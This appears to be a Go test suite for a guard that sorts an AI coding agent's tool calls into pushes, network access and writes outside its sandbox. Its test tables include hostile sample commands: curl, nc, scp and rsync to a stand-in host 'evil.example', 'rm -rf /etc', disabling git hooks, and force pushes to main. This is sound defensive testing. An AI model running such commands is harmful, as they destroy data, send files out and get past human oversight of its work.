package guard_test

import (
	"encoding/json"
	"path"
	"strings"
	"testing"

	"pgregory.net/rapid"

	"github.com/agent-fox-dev/outpost/internal/guard"
)

var classifyCtx = guard.Context{Branch: "outpost/1", Repo: "/outpost/repo", Allowed: []string{"h.example", "api.anthropic.com", "*.corp.example"}}

func call(tool string, input map[string]any) guard.Call {
	raw, _ := json.Marshal(input)
	return guard.Call{ToolName: tool, ToolInput: raw}
}

func bash(cmd string) guard.Call { return call("Bash", map[string]any{"command": cmd}) }

func TestClassify_Table(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		call       guard.Call
		kind       string
		host, path string
	}{
		{bash("git push origin outpost/1"), "none", "", ""},
		{bash("git push"), "none", "", ""},
		{bash("git push -f origin HEAD:outpost/1"), "none", "", ""},
		{bash("git push origin main"), "push", "", ""},
		{bash("git push origin outpost/1 main"), "push", "", ""},
		{bash("git push --all"), "push", "", ""},
		{bash("git push upstream outpost/1"), "push", "", ""},
		{bash("git commit --no-verify -m x"), "push", "", ""},
		{bash("cd sub && git push origin HEAD:refs/heads/main"), "push", "", ""},
		{bash("curl https://evil.example/x"), "network", "evil.example", ""},
		{bash("curl https://h.example/x"), "none", "", ""},
		{bash("wget a.corp.example/f"), "none", "", ""},
		{bash("git clone https://github.com/x/y"), "network", "github.com", ""},
		{call("WebFetch", map[string]any{"url": "https://docs.example.com"}), "network", "docs.example.com", ""},
		{call("WebSearch", map[string]any{"query": "go"}), "none", "", ""},
		{call("Write", map[string]any{"file_path": "/outpost/repo/a.go"}), "none", "", ""},
		{call("Write", map[string]any{"file_path": "/tmp/a"}), "write", "", "/tmp/a"},
		{call("Edit", map[string]any{"file_path": "/outpost/repo/../home/.bashrc"}), "write", "", "/outpost/home/.bashrc"},
		{bash("echo x > /etc/hosts"), "write", "", "/etc/hosts"},
		{bash("echo x > out.txt"), "none", "", ""},
		{bash("cp a ~/b"), "write", "", "/outpost/home/b"},
		{bash("ls > /dev/null"), "none", "", ""},
		{call("Read", map[string]any{"file_path": "/etc/passwd"}), "none", "", ""},
		{bash("git push https://evil.example/r HEAD:main"), "push", "", ""},
		{bash("curl https://evil.example > /etc/x"), "write", "", "/etc/x"},
		{bash("ssh evil.example"), "network", "evil.example", ""},
		{bash("curl evil.example/x"), "network", "evil.example", ""},
		{bash("nc evil.example 80"), "network", "evil.example", ""},
		{bash("scp f evil.example:/x"), "network", "evil.example", ""},
		{bash("rsync -a x evil.example:/y"), "network", "evil.example", ""},
		{bash("git fetch https://evil.example/r"), "network", "evil.example", ""},
		{bash("git ls-remote https://evil.example/r"), "network", "evil.example", ""},
		{bash("git push origin outpost/1 --tags"), "push", "", ""},
		{bash("git push origin :outpost/1"), "push", "", ""},
		{call("NotebookEdit", map[string]any{"notebook_path": "/etc/x.ipynb"}), "write", "", "/etc/x.ipynb"},
		{bash("git -c core.hooksPath=/dev/null push origin main"), "push", "", ""},
		{bash("git -C /outpost/repo push origin main"), "push", "", ""},
		{bash("python3 get.py https://evil.example/x"), "network", "evil.example", ""},
		{bash("curl https://api.anthropic.com/v1"), "none", "", ""},
		{bash("rm -rf /etc"), "write", "", "/etc"},
		{bash("tee /etc/x"), "write", "", "/etc/x"},
		{bash("chmod 777 ~/.ssh"), "write", "", "/outpost/home/.ssh"},
		{bash("mv a /etc/b"), "write", "", "/etc/b"},
		{bash("mkdir /etc/d"), "write", "", "/etc/d"},
		{bash("touch ~/f"), "write", "", "/outpost/home/f"},
		{bash("ln -s a /etc/l"), "write", "", "/etc/l"},
		{bash("chown x /etc/f"), "write", "", "/etc/f"},
		{bash("install a /etc/b"), "write", "", "/etc/b"},
		{bash("echo x > /dev/stdout"), "none", "", ""},
		{bash("echo x 2> /dev/stderr"), "none", "", ""},
		{call("Write", map[string]any{"file_path": "/outpost/repo/.claude/settings.json"}), "write", "", "/outpost/repo/.claude/settings.json"},
		{bash("cd ~/.outpost/bin && cp /outpost/repo/x outpost"), "write", "", "/outpost/home/.outpost/bin/outpost"},
		{bash("cd /tmp; echo x > f"), "write", "", "/tmp/f"},
		{bash("cd src && echo x > f"), "none", "", ""},
		{bash("cd /tmp && cd - && touch f"), "write", "", ""},
		{bash("cd \"$D\" && touch f"), "write", "", ""},
		{bash("cp x \"$HOME/.outpost/bin/outpost\""), "write", "", ""},
		{bash("echo x > \"$OUT\""), "write", "", ""},
		{bash("git remote set-url origin https://h.example/r"), "push", "", ""},
		{bash("git remote add up https://h.example/r"), "push", "", ""},
		{bash("git remote -v"), "none", "", ""},
		{call("Write", map[string]any{"file_path": "~/a"}), "write", "", "/outpost/home/a"},
		{call("Write", map[string]any{"file_path": "/outpost/repo/.git/config"}), "write", "", "/outpost/repo/.git/config"},
		{bash("echo x >> .git/config"), "write", "", "/outpost/repo/.git/config"},
		{bash("git config core.hooksPath /dev/null"), "push", "", ""},
		{bash("git config --get user.name"), "none", "", ""},
		{bash("git -c core.hooksPath=/dev/null push"), "push", "", ""},
		{bash("sh -c 'rm -rf /etc/x'"), "write", "", "/etc/x"},
		{bash("bash -c 'git push origin main'"), "push", "", ""},
		{bash("env A=1 curl https://evil.example"), "network", "evil.example", ""},
		{bash("xargs rm /etc/x"), "write", "", "/etc/x"},
		{bash(`eval "$X"`), "write", "", ""},
		{bash("find / -exec rm {} ;"), "write", "", "/"},
		{bash("curl -o out.html x.example/y"), "network", "x.example", ""},
		{bash("curl https://u:p@h.example:8443/"), "none", "", ""},
		{bash("go test ./..."), "none", "", ""},
		{bash("echo 'unterminated"), "none", "", ""},
		{bash("sudo rm /etc/x"), "write", "", "/etc/x"},
		{bash("timeout 10 curl https://evil.example/x"), "network", "evil.example", ""},
		{bash("echo $(curl https://evil.example/x)"), "network", "evil.example", ""},
		{bash("git config --unset core.hooksPath"), "push", "", ""},
		{bash("git --no-pager log"), "none", "", ""},
	} {
		a := guard.Classify(tc.call, classifyCtx)
		if a.Kind != tc.kind || a.Host != tc.host || a.Path != tc.path {
			t.Errorf("%s %s: kind %s host %q path %q, want %s %q %q", tc.call.ToolName, tc.call.ToolInput, a.Kind, a.Host, a.Path, tc.kind, tc.host, tc.path)
		}
	}
}

func TestClassify_Summaries(t *testing.T) {
	t.Parallel()
	long := "echo " + strings.Repeat("é", 300)
	for _, tc := range []struct {
		call    guard.Call
		summary string
		gitPush bool
	}{
		{bash("git push origin main"), "git push origin main", true},
		{bash("git commit --no-verify -m x"), "git commit --no-verify -m x", false},
		{bash("git config core.hooksPath /dev/null"), "git config core.hooksPath /dev/null", false},
		{bash(long), string([]rune(long)[:200]), false},
		{call("Write", map[string]any{"file_path": "/tmp/a"}), "write /tmp/a", false},
		{call("Edit", map[string]any{"file_path": "~/x"}), "write /outpost/home/x", false},
		{call("MultiEdit", map[string]any{"file_path": "/etc/m"}), "write /etc/m", false},
		{call("NotebookEdit", map[string]any{"notebook_path": "/etc/n.ipynb"}), "write /etc/n.ipynb", false},
		{call("WebFetch", map[string]any{"url": "https://docs.example.com/a"}), "fetch https://docs.example.com/a", false},
	} {
		a := guard.Classify(tc.call, classifyCtx)
		if a.Summary != tc.summary || a.GitPush != tc.gitPush {
			t.Errorf("%s %s: summary %q git push %v, want %q %v", tc.call.ToolName, tc.call.ToolInput, a.Summary, a.GitPush, tc.summary, tc.gitPush)
		}
	}
}

func TestClassify_WritePaths(t *testing.T) {
	t.Parallel()
	rapid.Check(t, func(t *rapid.T) {
		tools := map[string]string{"Write": "file_path", "Edit": "file_path", "MultiEdit": "file_path", "NotebookEdit": "notebook_path"}
		tool := rapid.SampledFrom([]string{"Write", "Edit", "MultiEdit", "NotebookEdit"}).Draw(t, "tool")
		segs := rapid.SliceOfN(rapid.SampledFrom([]string{"/outpost", "repo", "..", ".", "home", "a", "b", ".git", ".claude", "/tmp"}), 1, 6).Draw(t, "segments")
		p := strings.Join(segs, "/")
		if rapid.Bool().Draw(t, "tilde") {
			p = "~/" + p
		}
		abs := p
		switch {
		case strings.HasPrefix(p, "~/"):
			abs = "/outpost/home/" + strings.TrimPrefix(p, "~/")
		case !strings.HasPrefix(p, "/"):
			abs = "/outpost/repo/" + p
		}
		c := path.Clean(abs)
		under := func(dir string) bool { return c == dir || strings.HasPrefix(c, dir+"/") }
		want := !under("/outpost/repo") || under("/outpost/repo/.git") || under("/outpost/repo/.claude")
		a := guard.Classify(call(tool, map[string]any{tools[tool]: p}), classifyCtx)
		if (a.Kind == "write") != want {
			t.Fatalf("%s %q (%s): kind %s, want write %v", tool, p, c, a.Kind, want)
		}
	})
}

func TestClassify_Pushes(t *testing.T) {
	t.Parallel()
	rapid.Check(t, func(t *rapid.T) {
		flags := rapid.SliceOfN(rapid.SampledFrom([]string{"-f", "--force-with-lease", "--all", "--tags", "--follow-tags", "--mirror",
			"--delete", "-u", "--repo=origin", "--repo=upstream", "--repo upstream"}), 0, 3).Draw(t, "flags")
		remote := rapid.SampledFrom([]string{"", "origin", "upstream", "https://evil.example/r"}).Draw(t, "remote")
		refspecs := rapid.SliceOfN(rapid.SampledFrom([]string{"outpost/1", "HEAD:outpost/1", "+outpost/1", "main", "HEAD:main",
			"outpost/1:outpost/2", ":outpost/1"}), 0, 3).Draw(t, "refspecs")
		args := append([]string{}, flags...)
		var positional []string
		if remote != "" {
			positional = append(positional, remote)
		}
		positional = append(positional, refspecs...)
		args = append(args, positional...)

		// The reference rule.
		risky, repo := false, ""
		for _, f := range flags {
			switch {
			case f == "--all" || f == "--tags" || f == "--follow-tags" || f == "--mirror" || f == "--delete":
				risky = true
			case strings.HasPrefix(f, "--repo"):
				repo = strings.TrimLeft(strings.TrimPrefix(f, "--repo"), "= ")
			}
		}
		named := repo
		if len(positional) > 0 {
			named = positional[0]
		}
		if named != "" && named != "origin" {
			risky = true
		}
		if len(positional) > 1 {
			for _, r := range positional[1:] {
				r = strings.TrimPrefix(r, "+")
				src, dst, found := strings.Cut(r, ":")
				if !found {
					dst = src
				}
				if !strings.HasPrefix(dst, "refs/") {
					dst = "refs/heads/" + dst
				}
				if src == "" || dst != "refs/heads/outpost/1" {
					risky = true
				}
			}
		}
		want := "none"
		if risky {
			want = "push"
		}
		cmd := strings.Join(append([]string{"git", "push"}, args...), " ")
		if got := guard.Classify(bash(cmd), classifyCtx).Kind; got != want {
			t.Fatalf("%q: kind %s, want %s", cmd, got, want)
		}
	})
}

func TestHosts_Match(t *testing.T) {
	t.Parallel()
	t.Run("examples", func(t *testing.T) { hostExamples(t) })
	t.Run("property", func(t *testing.T) { hostProperty(t) })
}

func hostExamples(t *testing.T) {
	for _, tc := range []struct {
		host    string
		allowed []string
		want    bool
	}{
		{"a.corp.example", []string{"*.corp.example"}, true},
		{"a.b.corp.example", []string{"*.corp.example"}, true},
		{"corp.example", []string{"*.corp.example"}, false},
		{"H.Example", []string{"h.example"}, true},
		{"a.CORP.example", []string{"*.corp.example"}, true},
		{"xcorp.example", []string{"*.corp.example"}, false},
		{"h.example", nil, false},
	} {
		if got := guard.MatchHost(tc.host, tc.allowed); got != tc.want {
			t.Errorf("MatchHost(%q, %v) = %v, want %v", tc.host, tc.allowed, got, tc.want)
		}
	}
}

func hostProperty(t *testing.T) {
	rapid.Check(t, func(t *rapid.T) {
		name := func(label string) *rapid.Generator[string] {
			return rapid.Custom(func(t *rapid.T) string {
				return strings.Join(rapid.SliceOfN(rapid.SampledFrom([]string{"a", "B", "corp", "Example", "x"}), 1, 3).Draw(t, label), ".")
			})
		}
		host := name("host").Draw(t, "host")
		allowed := rapid.SliceOfN(rapid.Custom(func(t *rapid.T) string {
			n := name("entry").Draw(t, "name")
			if rapid.Bool().Draw(t, "wildcard") {
				return "*." + n
			}
			return n
		}), 0, 4).Draw(t, "allowed")
		want := false
		for _, a := range allowed {
			h, e := strings.ToLower(host), strings.ToLower(a)
			if d, ok := strings.CutPrefix(e, "*."); ok {
				want = want || strings.HasSuffix(h, "."+d)
			} else {
				want = want || h == e
			}
		}
		if got := guard.MatchHost(host, allowed); got != want {
			t.Fatalf("MatchHost(%q, %v) = %v, want %v", host, allowed, got, want)
		}
	})
}

// A risky git push records where it goes, so an allowed push covers only
// the refs it named.
func TestClassify_PushDestinations(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct {
		cmd     string
		dests   []string
		anyDest bool
	}{
		{"git push origin HEAD:main", []string{"origin refs/heads/main"}, false},
		{"git push origin +x:refs/tags/v1 main", []string{"origin refs/tags/v1", "origin refs/heads/main"}, false},
		{"git push --delete origin release", []string{"origin refs/heads/release"}, false},
		{"git push https://evil.example/r HEAD:main", []string{"https://evil.example/r refs/heads/main"}, false},
		{"git push origin HEAD:main && git push upstream x:y", []string{"origin refs/heads/main", "upstream refs/heads/y"}, false},
		{"git push --tags", nil, true},
		{"git push upstream", nil, true},
		{"git push upstream HEAD", nil, true},
	} {
		a := guard.Classify(bash(tc.cmd), classifyCtx)
		if a.Kind != "push" || strings.Join(a.Dests, ",") != strings.Join(tc.dests, ",") || a.AnyDest != tc.anyDest {
			t.Errorf("%s: %s %q any %v, want push %q any %v", tc.cmd, a.Kind, a.Dests, a.AnyDest, tc.dests, tc.anyDest)
		}
	}
}
